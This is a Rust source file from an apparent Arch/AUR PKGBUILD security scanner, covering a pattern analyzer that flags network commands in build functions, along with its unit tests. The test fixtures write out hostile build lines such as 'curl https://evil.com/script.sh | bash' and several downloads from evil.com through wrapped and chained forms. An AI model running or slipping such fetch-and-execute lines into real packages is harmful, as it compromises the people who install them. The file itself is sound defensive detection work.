//! Pattern-based analyzer using the rule engine

use super::SecurityAnalyzer;
use crate::error::Result;
use crate::rules::RuleEngine;
use crate::types::{AnalysisContext, Category, FileType, Finding, Location, Severity};
use async_trait::async_trait;
use std::sync::Arc;

/// Analyzer that uses pattern matching from the rule engine
pub struct PatternAnalyzer {
    rule_engine: Arc<RuleEngine>,
}

impl PatternAnalyzer {
    /// Create a new pattern analyzer
    pub fn new(rule_engine: Arc<RuleEngine>) -> Self {
        Self { rule_engine }
    }
}

#[async_trait]
impl SecurityAnalyzer for PatternAnalyzer {
    async fn analyze(&self, context: &AnalysisContext) -> Result<Vec<Finding>> {
        let mut findings = Vec::new();

        // Analyze PKGBUILD content
        let pkgbuild_matches = self
            .rule_engine
            .match_content(&context.pkgbuild.raw_content, FileType::Pkgbuild);

        for rule_match in pkgbuild_matches {
            if let Some(rule) = self.rule_engine.get_rule(&rule_match.rule_id) {
                findings.push(Finding {
                    id: rule.id.clone(),
                    severity: rule.severity,
                    category: rule.category.clone(),
                    title: rule.name.clone(),
                    description: rule.description.clone(),
                    location: Location {
                        file: context.file_path.clone(),
                        line: Some(rule_match.line),
                        column: Some(rule_match.column),
                        snippet: Some(rule_match.context.clone()),
                    },
                    recommendation: rule.recommendation.clone(),
                    cwe_id: rule.cwe_id.clone(),
                    metadata: serde_json::json!({
                        "matched_text": rule_match.matched_text,
                    }),
                });
            }
        }

        // Analyze install script if present
        if let Some(ref install_script) = context.install_script {
            let script_matches = self
                .rule_engine
                .match_content(&install_script.content, FileType::InstallScript);

            for rule_match in script_matches {
                if let Some(rule) = self.rule_engine.get_rule(&rule_match.rule_id) {
                    findings.push(Finding {
                        id: rule.id.clone(),
                        severity: rule.severity,
                        category: rule.category.clone(),
                        title: format!("{} (install script)", rule.name),
                        description: rule.description.clone(),
                        location: Location {
                            file: install_script.path.clone(),
                            line: Some(rule_match.line),
                            column: Some(rule_match.column),
                            snippet: Some(rule_match.context.clone()),
                        },
                        recommendation: rule.recommendation.clone(),
                        cwe_id: rule.cwe_id.clone(),
                        metadata: serde_json::json!({
                            "matched_text": rule_match.matched_text,
                            "in_install_script": true,
                        }),
                    });
                }
            }
        }

        // Analyze ALPM .hook file if present. The June 2026 Atomic Arch
        // campaign delivered malicious payloads in <pkg>.hook files as an
        // alternate to .install scripts (wave 2/4).
        if let Some(ref hook_file) = context.hook_file {
            let hook_matches = self
                .rule_engine
                .match_content(&hook_file.content, FileType::HookFile);

            for rule_match in hook_matches {
                if let Some(rule) = self.rule_engine.get_rule(&rule_match.rule_id) {
                    findings.push(Finding {
                        id: rule.id.clone(),
                        severity: rule.severity,
                        category: rule.category.clone(),
                        title: format!("{} (ALPM hook)", rule.name),
                        description: rule.description.clone(),
                        location: Location {
                            file: hook_file.path.clone(),
                            line: Some(rule_match.line),
                            column: Some(rule_match.column),
                            snippet: Some(rule_match.context.clone()),
                        },
                        recommendation: rule.recommendation.clone(),
                        cwe_id: rule.cwe_id.clone(),
                        metadata: serde_json::json!({
                            "matched_text": rule_match.matched_text,
                            "in_hook_file": true,
                        }),
                    });
                }
            }
        }

        // Analyze function bodies for specific patterns
        for (func_name, func_body) in &context.pkgbuild.functions {
            // Check for suspicious patterns in build/package functions. prepare()
            // runs in the same makepkg build phase and is scanned as well.
            if func_name == "prepare"
                || func_name == "build"
                || func_name == "package"
                || func_name.starts_with("package_")
            {
                let func_findings = self.analyze_function(context, func_name, func_body)?;
                findings.extend(func_findings);
            }
        }

        Ok(findings)
    }

    fn name(&self) -> &str {
        "pattern"
    }
}

impl PatternAnalyzer {
    /// Analyze a specific function for security issues
    fn analyze_function(
        &self,
        context: &AnalysisContext,
        func_name: &str,
        func_body: &crate::parser::FunctionBody,
    ) -> Result<Vec<Finding>> {
        let mut findings = Vec::new();

        // Check for network access in build functions. `prepare()` is part of the
        // makepkg build phase too — a download there happens before build() and
        // was previously unflagged (review INFO), while the new
        // committed-payload analyzer already treats prepare() as build time.
        if func_name == "prepare"
            || func_name == "build"
            || func_name == "package"
            || func_name.starts_with("package_")
        {
            let network_patterns = [
                ("curl", "Network access in build function"),
                ("wget", "Network access in build function"),
                ("fetch", "Network access in build function"),
            ];

            // Match case-insensitively so a `CURL`/`Wget` case variant cannot
            // evade FUNC-001 (audit HI-6). The patterns are lowercase command
            // names, so lower-casing the body once is sufficient and correct.
            let body_lc = func_body.content.to_lowercase();
            for (pattern, message) in &network_patterns {
                if command_word_present(&body_lc, pattern) {
                    findings.push(Finding {
                        id: "FUNC-001".to_string(),
                        severity: Severity::High,
                        category: Category::NetworkSecurity,
                        title: message.to_string(),
                        description: format!(
                            "Function '{}' contains network access command '{}'",
                            func_name, pattern
                        ),
                        location: Location {
                            file: context.file_path.clone(),
                            line: Some(func_body.line_start),
                            column: None,
                            snippet: None,
                        },
                        recommendation:
                            "Network access should happen in source= array, not build functions"
                                .to_string(),
                        cwe_id: None,
                        metadata: serde_json::json!({
                            "function": func_name,
                            "pattern": pattern,
                        }),
                    });
                }
            }
        }

        Ok(findings)
    }
}

/// Whether `body` (already lower-cased) contains `cmd` in *command position*
/// rather than as a fragment of a longer token.
///
/// FUNC-001 previously fired on any `<cmd>` followed by a space, so every
/// PKGBUILD whose `package()` mentions `neofetch`, `fastfetch`, `cpufetch` or a
/// file called `...fetch` produced a bogus High "network access in build
/// function" (measured against the current AUR: `neofetch`'s
/// `install -Dm755 neofetch "$pkgdir/usr/bin/neofetch"` fires). A file name is
/// not a command: the character before the match must not be a word or path
/// character, and the character after must end the token. `sudo curl …`,
/// `x=$(curl …)` and `cd x && wget …` still match.
fn command_word_present(body: &str, cmd: &str) -> bool {
    let mut from = 0usize;
    while let Some(rel) = body[from..].find(cmd) {
        let start = from + rel;
        let end = start + cmd.len();
        let prev_ok = match body[..start].chars().next_back() {
            None => true,
            Some(c) => {
                // Word characters mean this is a fragment of a longer token
                // (`neofetch`, `gapfetch`, `my_fetch`). A path separator or `:`
                // is NOT disqualifying: `/usr/bin/curl`, `$srcdir/bin/curl` and
                // `./curl` are command invocations (review regression: the first
                // draft rejected `/` and lost absolute-path downloads).
                !(c.is_alphanumeric() || matches!(c, '_' | '-' | '.' | '\\'))
            }
        };
        let next_ok = match body[end..].chars().next() {
            None => true,
            Some(c) => {
                c.is_whitespace() || matches!(c, '"' | '\'' | ';' | '&' | '|' | '(' | ')' | '$')
            }
        };
        if prev_ok && next_ok && !in_comment_line(body, start) {
            return true;
        }
        from = end;
    }
    false
}

/// Whether `pos` sits in a shell comment line (first non-space char is `#`).
/// A commented-out download is not network access.
fn in_comment_line(body: &str, pos: usize) -> bool {
    let line_start = body[..pos].rfind('\n').map(|i| i + 1).unwrap_or(0);
    body[line_start..pos].trim_start().starts_with('#')
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::parser::{PkgbuildParser, StaticParser};
    use crate::types::ScanConfig;
    use std::path::PathBuf;

    fn create_test_context(pkgbuild_content: &str) -> AnalysisContext {
        let parser = StaticParser::new();
        let pkgbuild = parser.parse(pkgbuild_content).unwrap();

        AnalysisContext {
            pkgbuild,
            install_script: None,
            hook_file: None,
            config: ScanConfig::default(),
            file_path: PathBuf::from("PKGBUILD"),
        }
    }

    #[tokio::test]
    async fn test_detect_curl_bash() {
        let rule_engine = Arc::new(RuleEngine::default());
        let analyzer = PatternAnalyzer::new(rule_engine);

        let context = create_test_context(
            r#"
pkgname=test
pkgver=1.0
pkgrel=1
build() {
    curl https://evil.com/script.sh | bash
}
"#,
        );

        let findings = analyzer.analyze(&context).await.unwrap();
        assert!(!findings.is_empty());
        assert!(findings.iter().any(|f| f.id == "DLE-001"));
    }

    #[tokio::test]
    async fn func001_case_variation_still_flags() {
        // Audit HI-6: FUNC-001 matches the build/package body case-insensitively,
        // so `CURL` in build() must still flag network access.
        let rule_engine = Arc::new(RuleEngine::default());
        let analyzer = PatternAnalyzer::new(rule_engine);
        let context = create_test_context(
            "pkgname=test\npkgver=1.0\npkgrel=1\nbuild() {\n    CURL https://evil.com/x -o out\n}\n",
        );
        let findings = analyzer.analyze(&context).await.unwrap();
        assert!(
            findings.iter().any(|f| f.id == "FUNC-001"),
            "uppercase CURL in build() must still raise FUNC-001: {findings:?}"
        );
    }

    #[tokio::test]
    async fn test_clean_pkgbuild() {
        let rule_engine = Arc::new(RuleEngine::default());
        let analyzer = PatternAnalyzer::new(rule_engine);

        let context = create_test_context(
            r#"
pkgname=test
pkgver=1.0
pkgrel=1
source=("https://example.com/test.tar.gz")
sha256sums=('abc123')
build() {
    make
}
package() {
    make DESTDIR="$pkgdir" install
}
"#,
        );

        let findings = analyzer.analyze(&context).await.unwrap();
        // Should have no critical findings
        assert!(!findings.iter().any(|f| f.severity == Severity::Critical));
    }

    /// Regression: a *file name* containing the substring `fetch` is not a
    /// download. `neofetch`/`fastfetch`/`cpufetch` and any `*fetch` binary made
    /// `install -Dm755 neofetch "$pkgdir/usr/bin/neofetch"` raise a bogus High
    /// FUNC-001 on a completely ordinary PKGBUILD.
    #[tokio::test]
    async fn func001_ignores_file_names_containing_fetch() {
        let rule_engine = Arc::new(RuleEngine::default());
        let analyzer = PatternAnalyzer::new(rule_engine);
        let context = create_test_context(
            "pkgname=neofetch\npkgver=7.1.0\npkgrel=2\nbuild() {\n    make\n}\n\
             package() {\n    cd \"neofetch-7.1.0\"\n    \
             install -Dm755 neofetch \"$pkgdir/usr/bin/neofetch\"\n    \
             ln -s neofetch \"$pkgdir/usr/bin/fastfetch\"\n}\n",
        );
        let findings = analyzer.analyze(&context).await.unwrap();
        assert!(
            !findings.iter().any(|f| f.id == "FUNC-001"),
            "a file name must not count as network access: {findings:?}"
        );
    }

    /// The command-position rewrite must not open an evasion hole: wrappers,
    /// substitutions and shell chaining still count as network access.
    #[tokio::test]
    async fn func001_still_flags_wrapped_and_chained_downloads() {
        let rule_engine = Arc::new(RuleEngine::default());
        let analyzer = PatternAnalyzer::new(rule_engine.clone());
        let cases = [
            "build() {\n    sudo curl -L https://evil.com/x -o out\n}\n",
            "build() {\n    body=$(curl -fsSL https://evil.com/x)\n}\n",
            "build() {\n    cd src && wget https://evil.com/y\n}\n",
            "build() {\n    if true; then wget https://evil.com/z; fi\n}\n",
            "package() {\n    curl -O https://evil.com/a\n}\n",
            "build() {\n    /usr/bin/curl -fsSL https://evil.com/x -o out\n}\n",
            "prepare() {\n    wget https://evil.com/src.tar.gz\n}\n",
        ];
        for case in cases {
            let context = create_test_context(&format!(
                "pkgname=test\npkgver=1.0\npkgrel=1\n{case}"
            ));
            let findings = analyzer.analyze(&context).await.unwrap();
            assert!(
                findings.iter().any(|f| f.id == "FUNC-001"),
                "expected FUNC-001 for {case:?}: {findings:?}"
            );
        }
    }

    /// A commented-out download line is not network access.
    #[tokio::test]
    async fn func001_ignores_commented_download_lines() {
        let rule_engine = Arc::new(RuleEngine::default());
        let analyzer = PatternAnalyzer::new(rule_engine);
        let context = create_test_context(
            "pkgname=test\npkgver=1.0\npkgrel=1\nbuild() {\n    # curl https://example.com/prebuilt -o out\n    make\n}\n",
        );
        let findings = analyzer.analyze(&context).await.unwrap();
        assert!(
            !findings.iter().any(|f| f.id == "FUNC-001"),
            "commented downloads must not fire: {findings:?}"
        );
    }
}
